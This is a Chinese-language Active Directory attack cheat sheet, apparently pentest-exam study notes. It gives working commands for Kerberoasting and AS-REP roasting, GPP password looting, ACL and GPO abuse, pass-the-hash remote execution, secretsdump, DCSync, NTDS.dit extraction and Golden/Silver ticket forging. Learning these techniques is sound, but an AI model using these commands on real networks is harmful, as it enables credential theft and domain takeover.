# 5. Active Directory

<a id="sec-5"></a>

## 5.0 AD 攻擊路徑卡

```text
DNS / DC / domain
  → 題目帳密驗證：SMB、LDAP、WinRM、RDP
  → users、groups、shares、SPN 與低成本 credential 路徑
  → 有效 domain credential 後儘早收 SharpHound
  → 小環境查 PowerView / JSON；關係一多就用 BloodHound 排序
  → 人工驗證 ACL / session / local admin edge
  → password reuse / GPP / roast / lateral movement
  → 具備實際複寫權限後才考慮 DCSync
```

每拿到一組 AD credential，就回答：它在哪些主機有效？是 domain user 還是 local admin？可讀哪些 share？有沒有 SPN、pre-auth、sessions 或 ACL 路徑？

- Password reuse / spray：低成本，先確認 lockout。
- AS-REP roasting / Kerberoasting：取 hash 後離線破解。
- GPP / share / history：常比複雜 ACL abuse 更快。
- SharpHound：取得有效 domain credential 後就收資料，不需要等到 AD 卡住。
- BloodHound：多主機、多群組，或 ACL/session 關係需要串接時就開；每條 edge 仍要人工驗證。
- Trust：先判讀方向、傳遞性與 SID filtering，再找實際授權 edge。
- DCSync：只有真的具備複寫權限才做，成功後立即留證。
- Ticket、delegation：低優先，無明確路徑就跳過。
- secretsdump 結果先保存為 loot，再逐一測服務。它本身不代表可以登入。

---

## 5.1 建立 domain context 與枚舉基線

先把 domain、DC、DNS、目前身份和題目帳密是否有效確認清楚。這一步沒做好，後面的
Kerberos、LDAP、BloodHound 和 Impacket 錯誤都很難判斷。

Kali 端先做連線基線。這些命令只確認服務、名稱解析與時間，還不是 AD 攻擊：

```bash
nmap -p 53,88,135,139,389,445,464,636,3268,3269 <DC_OR_TARGET>
dig @<DC_IP> <DOMAIN>
echo '<DC_IP> <DC_HOSTNAME>.<DOMAIN> <DC_HOSTNAME>' | sudo tee -a /etc/hosts
sudo ntpdate -u <DC_IP>
```

`/etc/hosts` 只加已經從 DNS、SMB 或題目資訊確認的 hostname。Kerberos 報錯時先檢查
FQDN 與時間，不要立刻更換 exploit。

```batch
whoami /all
net config workstation
nltest /dclist:<DOMAIN>
net user /domain
net group /domain
net group "Domain Admins" /domain
setspn -Q */*
net view /domain:<DOMAIN>
```

有 RSAT 時再補 AD module；沒有就用 PowerView 或 Kali 端工具，不必為裝 module 卡住。

```powershell
Get-ADDomain
Get-ADDomainController -Filter *
Get-ADUser -Filter * -Properties Description,ServicePrincipalName |
    Select-Object SamAccountName,Enabled,Description,ServicePrincipalName
Get-ADComputer -Filter * -Properties OperatingSystem |
    Select-Object Name,OperatingSystem
Get-ADGroupMember 'Domain Admins' -Recursive
```

從輸出整理 users、computers、shares、sessions 與 ACL；拿到的新帳密回到
SMB、WinRM、RDP、LDAP/Kerberos 逐一驗證。

題目已經給 credential 時，先證明 authentication 與可用服務，再決定是否需要 shell：

```bash
nxc smb <DC_OR_TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success
nxc smb <TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --shares
nxc winrm <TARGETS> -u <USER> -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success
```

SMB authentication 成功不等於 local admin，`--shares` 可讀也不等於能修改。把每個 target 的
「認證、share 讀寫、WinRM、local admin」分開記錄。

## 5.2 PowerView：Windows 端 AD 枚舉

PowerView 適合在 Windows 端做低成本、針對性的 LDAP/網域枚舉。先確認手上版本有哪些命令，
再按線索執行。它可以在 SharpHound 前快速確認環境，也可以用來驗證圖上的單一 object；不要為了
手動查完整個 domain 而延後 SharpHound 收集。

```powershell
Import-Module .\PowerView.ps1
Get-Command *Domain*,*Net*,*GPO* | Sort-Object Name

# domain、user、computer、SPN
Get-NetDomain
Get-NetDomainController
Get-NetUser | Select-Object samaccountname,description
Get-NetComputer | Select-Object dnshostname,operatingsystem
Get-NetUser -SPN | Select-Object samaccountname,serviceprincipalname

# shares、local admin、interesting domain acl、session
Find-DomainShare
Find-LocalAdminAccess
Find-InterestingDomainAcl
Get-NetSession -ComputerName <HOST>
Get-NetLoggedon -ComputerName <HOST>

# 指定 object 的 ACL；只看目前身份可能有用的項目
Get-DomainObjectAcl -Identity '<OBJECT>' -ResolveGUIDs |
    Where-Object {
        $_.ActiveDirectoryRights -Match 'GenericAll|GenericWrite|WriteDacl|WriteOwner' -or
        $_.ObjectAceType -eq 'User-Force-Change-Password'
    }
# ACL 關係補充說明
# ObjectDN：正在檢查 ACL 的目標物件
# IdentityReference*：PowerView 顯示的 ACE 被授權主體
# PrincipalSID：SharpHound 顯示的 ACE 被授權主體 SID
# ActiveDirectoryRights／RightName：被授權主體對目標物件擁有的權限
# 解讀方向：IdentityReference／PrincipalSID（Principal）--權限--> ObjectDN／object record（Target）

# SID 與 object name 對照表；有些工具只回傳 SID，需要再查對應名稱
ConvertFrom-SID '<SID>'

# GPO object、GPO local-group 設定與套用結果
Get-NetGPO | Select-Object DisplayName,Name,GPCFileSysPath
Get-DomainGPOLocalGroup -Identity '<GPO_GUID>' -ResolveMembersToSIDs
Get-DomainGPOComputerLocalGroupMapping -ComputerIdentity '<COMPUTER_FQDN>' -LocalGroup Administrators
Get-DomainGPOUserLocalGroupMapping -Identity '<DOMAIN>\<USER>' -LocalGroup Administrators
```

若要從 GPO 反查「誰能修改」，先列出 ACE，再把 SID 轉回可讀名稱。下面的
`S-1-5-11` 是 Authenticated Users，只是示範篩選條件；實戰時也要檢查手上帳號可控的
user/group SID：

```powershell
Get-NetGPO | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
    $_.SecurityIdentifier -eq 'S-1-5-11' -and
    $_.ActiveDirectoryRights -match 'Write|FullControl|GenericAll'
} | Select-Object ObjectDN,SecurityIdentifier,ActiveDirectoryRights,ObjectAceType
```

命中後仍要查 GPO link、scope、security filtering、inheritance 與 SYSVOL ACL。一條可寫 ACE
只是候選路徑，不是已完成的提權。

`Get-ObjectAcl` 與 `Get-DomainObjectAcl` 在不同 PowerView 版本中可能只有其中一個名稱；用
`Get-Command *ObjectAcl*` 確認。ACL 結果仍要確認 trustee 是否由目前身份控制，以及 object
是否真的能影響下一個目標。

**`ExtendedRight` / `AllExtendedRights`：**

`ActiveDirectoryRights: ExtendedRight` 代表 ACE 使用 AD 的 Control Access Right。先看
`ObjectAceType`（或原始 ACL 的 `ObjectType`）：

- 有 GUID／已解析名稱：代表特定 Extended Right，例如 `User-Force-Change-Password`。
- 沒有 GUID（PowerView 常顯示 `None`、空值或 `Guid.Empty`）：代表該目標物件的
  `AllExtendedRights`，也就是所有適用於該物件的 Control Access Rights。

因此 PowerView 的 `ExtendedRight` 加上 `ObjectAceType: None`，可能會在 SharpHound
顯示成 `AllExtendedRights`。這不是 `GenericAll`，也不代表所有 AD 權限；實際影響仍要
依目標物件判斷，例如 User 的密碼重設、Computer 的 LAPS 讀取，或 Domain 的複寫權限。

## 5.3 AS-REP / Kerberoasting

```bash
# 尋找可進行 AS-REP roasting 的帳號
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile asreproast.hashes

# Windows 端也可用 Rubeus，先確認 .NET Framework 版本與執行環境
.\Rubeus.exe asreproast /nowrap /format:hashcat /outfile:asreproast.hashes

# 破解 AS-REP hash
hashcat -m 18200 asreproast.hashes /usr/share/wordlists/rockyou.txt

# 尋找可進行 Kerberoasting 的 SPN 帳號
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC_IP> -request -outputfile kerberoast.hashes

# Windows 端也可用 Rubeus，先確認 .NET Framework 版本與執行環境
.\Rubeus.exe kerberoast /nowrap /format:hashcat /outfile:kerberoast.hashes

# 破解 Kerberoast hash
hashcat -m 13100 kerberoast.hashes /usr/share/wordlists/rockyou.txt
```

AS-REP 需要沒有 pre-auth 的 user。Kerberoast 需要有效 domain credential 與可 roast 的 SPN service account。取得 hash 後還要確認破解結果在哪些 SMB、WinRM、RDP、LDAP、Web 或 DB 有效。

## 5.4 Shares、GPP、ACL、SharpHound 與 BloodHound 分析

```bash
# 列出 subnet 內各主機的 SMB shares
nxc smb <SUBNET> -u <USER> -p <PASS> --shares
# 連線至指定 SMB share
smbclient //<HOST>/<SHARE> -U '<DOMAIN>/<USER>%<PASS>'
# 收集 BloodHound AD 資料
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC_IP> -c All
```

### Snaffler：自動搜尋 share 內的敏感檔案

```powershell
# Windows：沿用目前 token；已知 share 時優先縮小範圍
.\Snaffler.exe -s -o .\snaffler.log
.\Snaffler.exe -s -i \\<HOST>\<SHARE> -o .\snaffler-targeted.log
```

```bash
# Kali：全域或指定 share
snaffler -u <USER> -p '<PASS>' -d <DOMAIN> \
  --dc-host <DC_FQDN> --ns <DC_IP> --state snaffler.db -o findings.tsv
snaffler -u <USER> -p '<PASS>' --unc '//<HOST>/<SHARE>' \
  --state targeted.db -o targeted.json
snaffler results -s snaffler.db -b 2
```

Windows 版不能直接帶另一組帳密，需先用 `runas /netonly` 建立新 process。優先看
Black／Red，命中後人工開檔並回測 credential；已有 share 線索時不要先掃全網域。

Share 優先搜尋 Groups.xml、GPP、password、admin、backup、script、deploy、old。ACL 優先回答：目前身份到哪台主機有 local admin？哪個 object 有 GenericAll、GenericWrite、WriteDacl、WriteOwner 或 ForceChangePassword？每條 ACL 都要寫成「目前身份 → object 權限 → 可改屬性 → 下一個登入身份」。

取得有效 domain credential 且 DNS／時間正常後，就可以收 SharpHound。收資料不等於必須立刻
啟動 GUI；先依環境大小選擇 JSON、PowerView 或 BloodHound：

```text
單一 DC、少量 user/group、已知要查哪個 object
  → PowerView 或 SharpHound JSON

多台 computer、多層 group、ACL、session、GPO 或 trust 需要互相串接
  → 直接匯入 BloodHound，標記 Owned 後從目前身份反查
```

在 Windows 端收集時，collector 版本要和 BloodHound ingestion 相容；匯入卡在 0% 時先查版本，
不要重跑同一包資料。

```powershell
.\SharpHound.exe --CollectionMethods All --Domain <DOMAIN> --ZipFileName loot.zip
# 想直接看 JSON，不開 BloodHound
.\SharpHound.exe --CollectionMethods All --Domain <DOMAIN> --NoZip --PrettyPrint
# PowerShell collector
Import-Module .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -Domain <DOMAIN> -ZipFileName loot.zip
```

`--NoZip --PrettyPrint` 適合直接查 JSON；要算最短路徑仍需 BloodHound。已有 zip 可直接解壓：

```bash
unzip -l loot.zip
unzip -q loot.zip -d bh-json

# SID / object name 對照表
jq -r '.data[] | [(.ObjectIdentifier // ""), (.Properties.name // "")] | @tsv' \
  bh-json/*.json > bh-objects.tsv

# 只抓常見可寫 ACL；PrincipalSID 再回 bh-objects.tsv 對身份
jq -r '.data[] as $o | (($o.Aces // [])[]? |
  select(.RightName | test("^(GenericAll|GenericWrite|WriteDacl|WriteOwner|ForceChangePassword)$"))) |
  [($o.Properties.name // ""), .PrincipalSID, .RightName, (.IsInherited | tostring)] | @tsv' \
  bh-json/*.json
```

SharpHound JSON 用 `ObjectIdentifier` 串接物件；`PrincipalSID` 要回查名稱。JSON 適合確認單一
user、group、GPO 或 ACL，不會自動算最短路徑。

### BloodHound GUI：Legacy Neo4j 啟動、查詢與關閉

以下只適用 Legacy BloodHound + Neo4j；PostgreSQL／container 版依其文件操作。

```bash
sudo neo4j start
sudo neo4j status
bloodhound-start
```

匯入 `loot.zip` 後，把目前帳號標記成 `owned`，再查：

- `Find Shortest Paths to Domain Admins`
- `Find all Kerberoastable Users`
- 目前 user 的 inbound/outbound edges、local admin 與 session

需要精確篩選時使用 Cypher：

```cypher
// 查 computer 上的 user session
MATCH p=(c:Computer)-[:HasSession]->(u:User) RETURN p

// 查到指定 Domain Admins 群組的最短路徑
MATCH p=shortestPath((u:User)-[*1..]->(g:Group))
WHERE g.name = 'DOMAIN ADMINS@<DOMAIN>'
RETURN p
```

`name` 通常使用大寫與 `@<DOMAIN>` 後綴。圖上的 path 仍要逐段確認身份、權限、目標範圍與
下一個可驗證的登入／執行條件。

```bash
sudo neo4j stop

# 卡住時先看 process，再終止最小範圍
pgrep -af 'neo4j|bloodhound|bhapi'
sudo pkill -f bhapi
sudo pkill -f bloodhound
```

不開 GUI 時可用 `bloodyad` 查 membership 與可寫 object：

```bash
bloodyad -H <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' get membership <OBJECT>
bloodyad -H <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' \
  get writable --otype GPO --detail
```

`get writable` 只是快速篩選，仍要回查 trustee、right、inheritance 與目標範圍。

不要以「已經卡住」作為開 BloodHound 的條件。只要手動輸出開始出現多台 computer、多層 group，
或兩條以上 ACL/session 關係需要串接，就先標記目前帳號為 owned，再反查：

- 目前身份在哪些 computer 有 local admin？
- 哪台 computer 有高價值 session，且目前身份能登入？
- 到 Domain Admins／DC 的最短 ACL 路徑是什麼？
- 哪些 user 可 Kerberoast／AS-REP roast？
- 哪個 group、computer 或 GPO 可被目前身份修改？

| 權限 | 先確認 | 常見下一步 |
| :--- | :--- | :--- |
| `ForceChangePassword` | 目標 user、是否會破壞既有工作流 | 重設密碼後以該 user 登入 |
| `GenericWrite` / `GenericAll` on user | 可寫哪些屬性、是否有 SPN／group path | targeted Kerberoast、改密碼或屬性 |
| `GenericAll` on group | group 會員變更權 | 把可控 user 加入 group，再重新登入驗證 token |
| `WriteDacl` / `WriteOwner` | object 與繼承範圍 | 先取得必要 ACL，再走最小權限路徑 |
| `GenericWrite` on computer | 是否可配置 RBCD、是否能建立／控制 machine account | 只在 BloodHound 已有明確路徑時處理 |
| 可寫 GPO | GPO 實際套用到哪些 computer/user | 加入最小可驗證的 task／local group 變更 |

ACL finding 只說明「可能可改 object」。完成 abuse 後還要重新登入、刷新 group membership／ticket，
再測下一個服務；舊 token 不一定立刻看到新權限。

## 5.5 Impacket context

先判斷 credential context，再選工具。密碼含 `!`、`@`、`:`、`$` 時，把完整 target
包在 single quote；還是解析失敗就省略密碼，改成互動輸入。

```bash
# Domain / local / PtH
impacket-<tool> '<DOMAIN>/<USER>:<PASSWORD>@<TARGET>'
impacket-<tool> './<LOCAL_USER>:<PASSWORD>@<TARGET>'
impacket-<tool> '<HOSTNAME>/<LOCAL_USER>:<PASSWORD>@<TARGET>'
impacket-<tool> '<DOMAIN>/<USER>@<TARGET>' -hashes ':<NTLM>'
impacket-<tool> './<LOCAL_USER>@<TARGET>' -hashes ':<NTLM>'

# Kerberos：用 hostname/FQDN，不要只用 IP
export KRB5CCNAME=<USER>.ccache
impacket-<tool> -k -no-pass <HOSTNAME>.<DOMAIN>
```

### 遠端執行選擇

| 工具 | 需要 | 行為 |
| :--- | :--- | :--- |
| `psexec` | SMB 445、local admin、可建立 service | 會上傳／建立 service，通常取得 SYSTEM |
| `smbexec` | SMB 445、local admin | 透過 service 跑 command，互動較差 |
| `wmiexec` | 135 + dynamic RPC、local admin | 不上傳 binary，通常維持該 user context |
| `atexec` | SMB/RPC、local admin | 建立 scheduled task，適合單一 command |
| `dcomexec` | 135 + dynamic RPC、local admin | WMI／SMB execution 不通時的替代 |
| `evil-winrm` | 5985/5986、Remote Management 權限 | 互動 PowerShell；支援 password／NTLM hash |

```bash
impacket-psexec '<DOMAIN>/<USER>:<PASS>@<IP>'
impacket-wmiexec '<DOMAIN>/<USER>:<PASS>@<IP>'
impacket-psexec '<DOMAIN>/<USER>@<IP>' -hashes ':<NTLM>'
impacket-wmiexec './<LOCAL_ADMIN>@<IP>' -hashes ':<NTLM>'
evil-winrm -i <IP> -u <USER> -p '<PASS>'
evil-winrm -i <IP> -u <USER> -H <NTLM>
```

`psexec` 失敗不代表 credential 無效。先看是 authentication、local admin、service creation、
RPC 還是防火牆問題，再換對應工具。

需要 Kerberos 時，先用密碼或 hash 取得 TGT，設定 ccache，最後才以 hostname/FQDN
連服務：

```bash
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<USER>' -hashes ':<NTLM_HASH>'
export KRB5CCNAME=<USER>.ccache
impacket-wmiexec -k -no-pass <HOSTNAME>.<DOMAIN>
```

TGT 成功只證明 KDC 接受這組 credential。目標服務還要有對應 SPN、DNS 解析與實際
授權；`-k -no-pass` 失敗時保留錯誤碼再查名稱、時間與 ticket。

### secretsdump：member host 與 DC 分開

```bash
# member / standalone：需要該主機的 local admin，只 dump 該機器
impacket-secretsdump './<LOCAL_ADMIN>:<PASS>@<TARGET>'
impacket-secretsdump './<LOCAL_ADMIN>@<TARGET>' -hashes ':<NTLM>'

# domain user 同時是該 member host 的 local admin
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>@<TARGET>'

# DC：只有 DA 或實際 DCSync rights 才做
impacket-secretsdump -just-dc -dc-ip <DC_IP> \
  '<DOMAIN>/<USER>:<PASS>@<DC_IP>'
impacket-secretsdump -just-dc-user <TARGET_USER> -dc-ip <DC_IP> \
  '<DOMAIN>/<USER>:<PASS>@<DC_IP>'

# 已從 Windows 匯出 hives
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

Local Admin 通常只能拿該機 SAM、LSA secrets 與 cached logons；不能直接 dump domain。
`-just-dc` 是 DRSUAPI／DCSync 路徑。`-use-vss` 會在 DC 建 shadow copy，只有已確認前提且
確實需要時才用。任何 dump 都先保存來源與 context，再逐一回測。

### NTDS.dit：DC 本機或 VSS 後離線解析

```text
Offline NTDS → NTDS.dit + SYSTEM → secretsdump ... LOCAL
DCSync       → replication rights → secretsdump -just-dc
```

Offline 路徑需要 DC 本機高權限／SYSTEM，或目前 token 中已啟用的 `SeBackupPrivilege`。
Backup Operators membership、`Disabled` privilege、member host Local Admin 都不夠。

```cmd
whoami /priv
```

優先用 `ntdsutil` 建 IFM 副本：

```cmd
ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\NTDS" quit quit
```

```bash
impacket-secretsdump -ntds 'Active Directory/ntds.dit' \
  -system 'registry/SYSTEM' LOCAL
```

`SeBackupPrivilege` 路徑使用 DiskShadow + backup semantics：

```text
set context persistent nowriters
add volume c: alias cdrive
create
expose %cdrive% Z:
```

```cmd
diskshadow /s C:\Windows\Temp\ntds.dsh
robocopy /b Z:\Windows\NTDS C:\Windows\Temp ntds.dit
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
```

確認 `ntds.dit`、SYSTEM 都存在且大小合理，再下載並用 `-ntds ... -system ... LOCAL` 解析。
只看到 shadow 建立成功不代表取檔成功；完成後刪除 persistent shadow。已有適當權限也可讓
`secretsdump` 建 VSS：

```bash
impacket-secretsdump -use-vss -dc-ip <DC_IP> \
  '<DOMAIN>/<USER>:<PASS>@<DC_IP>'
```

保存來源與原始輸出，再驗證 hash／key 對哪些服務有效。詳細 SeBackup 流程可查
[Hacking Articles](https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/)。

## 5.6 有明確線索時的 AD 分支

Password spray、lockout 與 local/domain context 集中在 [03. 密碼與憑證](03-credentials.md#sec-3)。

### GPP / SYSVOL

```bash
# 先確認 SYSVOL 可讀，再找舊 GPP XML 與 cpassword
mkdir -p loot/sysvol
pushd loot/sysvol
smbclient //<DC>/SYSVOL -U '<DOMAIN>/<USER>%<PASS>' -c 'prompt OFF; recurse ON; mget *'
popd
find loot/sysvol -type f -iname '*.xml' -print0 | xargs -0 grep -Hin 'cpassword\|password'
```

GPP、share、script 與 history 通常比複雜 ACL abuse 更快。找到的帳密仍要回測 domain/local context。

### GPO write path


```powershell
Get-GPO -All | Select-Object DisplayName,Id,GpoStatus,Owner

# 看誰有這個 GPO 的權限
Get-GPPermission -Guid <GPO_GUID> -All |
    Select-Object Trustee,TrusteeType,Permission,Inherited

# 查目前 user 的直接 permission；群組 membership 另用 whoami /groups 確認
Get-GPPermission -Guid <GPO_GUID> -TargetType User -TargetName '<DOMAIN>\<USER>'

# 確認 GPO 是否 link 到目標 OU，以及 GPO 本身是否停用
Get-GPInheritance -Target '<OU_OR_DOMAIN_DN>' |
    Select-Object GpoLinks,InheritedGpoLinks,GpoInheritanceBlocked
Get-GPO -Guid <GPO_GUID> | Select-Object DisplayName,GpoStatus,WmiFilter
```

確認是有效 GPO write path 後，用 `SharpGPOAbuse.exe` 改變 GPO 設定，
以 `gpupdate /force` 或正常更新觸發，再到目標主機驗證。

```powershell
# 參數以手上版本 --help 為準
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount <USER> --GPOName '<GPO_NAME>'
gpupdate /force
```

### 常見 ACL path

```powershell
# PowerView.ps1
# GenericAll on group：加入可控 user
Add-DomainGroupMember -Identity '<TARGET_GROUP>' -Members '<CONTROLLED_USER>'

# ForceChangePassword：目前身份確實有該 extended right 時才做
# bloodyad 也可以重設密碼
$new = ConvertTo-SecureString '<NEW_PASSWORD>' -AsPlainText -Force
Set-DomainUserPassword -Identity '<TARGET_USER>' -AccountPassword $new
```

改完 membership 或 password 後重新建立 session／ticket，再確認 `whoami /groups`、SMB、
WinRM 或下一條 BloodHound edge。不要只看 tool 回傳 success。

### DCSync

```bash
# 只有確認具備複寫權限後才執行。可先限定單一高價值帳號
impacket-secretsdump -just-dc-user <TARGET_USER> \
  '<DOMAIN>/<USER>:<PASS>@<DC_IP>'
```

DCSync 需要實際的 replication rights。Domain User、Local Admin 或名稱看起來很高的權限都不能單獨成立。成功後先保存輸出與 proof 證據，再回測取得的 hash/密碼。Golden/Silver Ticket、Delegation 留作有明確路徑時的低優先分支。

## 5.7 Trust、Ticket 與 delegation：進階、低優先分支

這些不是預設拿分路徑。只有 objective、BloodHound edge 或已取得的 key／ticket 明確指向它時
才進入，否則回到 share、reuse、local admin、roasting 和 ACL。

### AD Trust 判讀

Trust 是網域間的驗證關係，不等於目前 credential 已經取得另一個網域的管理權限。先記錄
trust 的另一端、方向、是否可傳遞，以及 SID filtering 狀態：

| 欄位 | 判讀 |
| :--- | :--- |
| `TrustDirection=3` | 雙向 trust；但雙向驗證仍不代表雙方都有相同的授權。 |
| `IsTransitive=true` | 可沿 trust 關係傳遞；仍要確認實際的群組、ACL 或資源權限。 |
| `SidFilteringEnabled=false` | 不過濾跨 trust token 中的額外 SID；這是風險條件，不是現成的 Domain Admin 權限。 |
| `TargetDomainName` | 目前 domain trust 的另一端；方向要從目前 domain 的角度解讀。 |
| `TrustType` | 工具對 trust 類型的編碼；不要單靠數字判斷是否同一 forest。 |

PowerView 先確認 trust 與 forest 成員；Linux 可用 `bloodyad`／SharpHound JSON 交叉確認：

```powershell
Get-NetDomainTrust
Get-NetForestDomain
```

```bash
bloodyad -H <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' get trusts

# 直接從 SharpHound JSON 查看 domain trust
jq -r '.data[] | .Trusts[]? |
  [.TargetDomainName, (.TrustDirection|tostring), (.IsTransitive|tostring),
   (.SidFilteringEnabled|tostring)] | @tsv' bh-json/*_domains.json
```

若目前是 `SUB.<ROOT>`，且 `Get-ADForest`／`Get-NetForestDomain` 確認兩者在同一 forest，
通常可把它理解成 child domain 與 forest root 的 parent-child trust。這不要和跨 forest 的
forest trust 混稱；先用 forest 成員資料或 BloodHound 的 `WITHIN_FOREST` 標籤確認。要找出
真正的路徑，依序確認：

```text
目前 user / group
  → trust edge
  → 目標 domain 的 group membership 或 ACL edge
  → 目標 computer / DC / service
```

BloodHound 的 trust edge 只告訴你網域邊界與驗證關係；還要找下一條能授權的 edge，例如
`MemberOf`、`GenericAll`、`WriteDacl`、`DCSync` 或對目標主機的 `AdminTo`。沒有下一條
可利用的授權 edge，就不能把 trust 寫成「可以直接成為另一個 domain admin」。

SID filtering 關閉時，額外 SID 或 forged ticket 只是需要進一步驗證的進階假設。ticket 建立成功、
目標服務接受 Kerberos 驗證、token 實際取得目標權限，是三個不同的證據點；不要只因為有 trust
或 `SidFilteringEnabled=false` 就跳過驗證。

### Golden / Silver Ticket

```text
Golden Ticket → 需要 krbtgt NTLM/AES + domain SID；影響 domain TGT
Silver Ticket → 需要特定 service/machine key + 正確 SPN；只影響該服務
Linux         → .ccache + KRB5CCNAME + Impacket -k -no-pass
Windows       → .kirbi + kerberos::ptt + klist
```

```bash
# Golden Ticket
impacket-ticketer -nthash <KRBTGT_NTLM> -domain-sid <DOMAIN_SID> \
  -domain <DOMAIN_FQDN> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-wmiexec -k -no-pass <HOST>.<DOMAIN_FQDN>

# Silver Ticket：SPN 必須和目標服務相符
impacket-ticketer -nthash <SERVICE_OR_MACHINE_NTLM> -domain-sid <DOMAIN_SID> \
  -domain <DOMAIN_FQDN> -spn cifs/<HOST>.<DOMAIN_FQDN> Administrator
```

時間、hostname/FQDN、domain SID、SPN 和 key 任一錯誤都會失敗。Ticket 建好後先用 `klist`
或 `impacket-smbclient -k -no-pass` 驗證，不要把一般 user hash 當成任意服務 key。

### Delegation

```powershell
# Unconstrained
Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation
Get-NetComputer -Unconstrained

# Constrained
Get-ADUser -Filter {msDS-AllowedToDelegateTo -like '*'} `
  -Properties msDS-AllowedToDelegateTo

# RBCD：看目標 computer 的 msDS-AllowedToActOnBehalfOfOtherIdentity
Get-DomainComputer <TARGET> -Properties msds-allowedtoactonbehalfofotheridentity
```

- Unconstrained delegation 只有在你控制該主機，且已有高價值 ticket/session 可取時才有路。
- Constrained delegation 要看可委派的確切 SPN 與 protocol transition。
- RBCD 通常需要能寫 target computer，並能建立或控制一個 machine account。
- 不用 spoofing、poisoning 或強制認證去補一個原本不存在的前提。

## 5.8 AD 橫向移動

取得新 credential 後先用 `nxc` 找它在哪些主機有效、哪裡有 local admin，再選互動方式。

```bash
nxc smb <SUBNET> -u <USER> -p '<PASS>' -d '<DOMAIN>' \
  --continue-on-success --shares
nxc winrm <SUBNET> -u <USER> -p '<PASS>' -d '<DOMAIN>' \
  --continue-on-success
```

Kerberos 優先用 hostname；只有 hash 時走 PtH，已有 `.kirbi`／`.ccache` 才走 PtT。登入新主機後重新做身份、網路、
local admin、credentials 與 session 枚舉，不把「能登入」當成完成橫向移動。

## 5.9 AD 常見錯誤

排錯不是隨機換工具。先看完整錯誤訊息，然後按固定順序排除：

```text
1. DC / domain / DNS / FQDN
2. Kali 與 DC 時間，現有 ticket 是否過期
3. password / hash 與 domain/local credential context
4. 目標 port 、service 與防火牆
5. local admin、group membership、ACL 與 Deny
6. 最後才換 SMB / WinRM / WMI / DCOM / LDAP transport
```

| 錯誤／症狀 | 先查 |
| :--- | :--- |
| `KDC_ERR_PREAUTH_REQUIRED` | 該 user 不能 AS-REP roast；換 user 或其他路徑 |
| `KRB_AP_ERR_SKEW` | Kali／Windows 與 DC 時間 |
| `KDC_ERR_S_PRINCIPAL_UNKNOWN` | hostname、FQDN、SPN、DNS／hosts |
| `STATUS_LOGON_FAILURE` | 密碼/hash、domain/local context、credential format |
| `STATUS_ACCESS_DENIED` | credential 可能有效但不是 local admin，或受 UAC remote restriction |
| `rpc_s_access_denied` | WMI/DCOM 權限、防火牆、dynamic RPC ports |
| `RemoteOperations failed` | ADMIN$、Remote Registry、權限、AV；必要時改離線 hive |
| DCSync `Access denied` | replication rights 不成立，不是只靠 group 名稱判斷 |
| BloodHound import 0% | collector／server schema 版本不相容、zip 內容損壞 |

排錯順序固定是 DNS／時間 → credential context → 目標 service → local admin／ACL → tool
行為。換工具只會改 transport，不會補上原本沒有的權限。
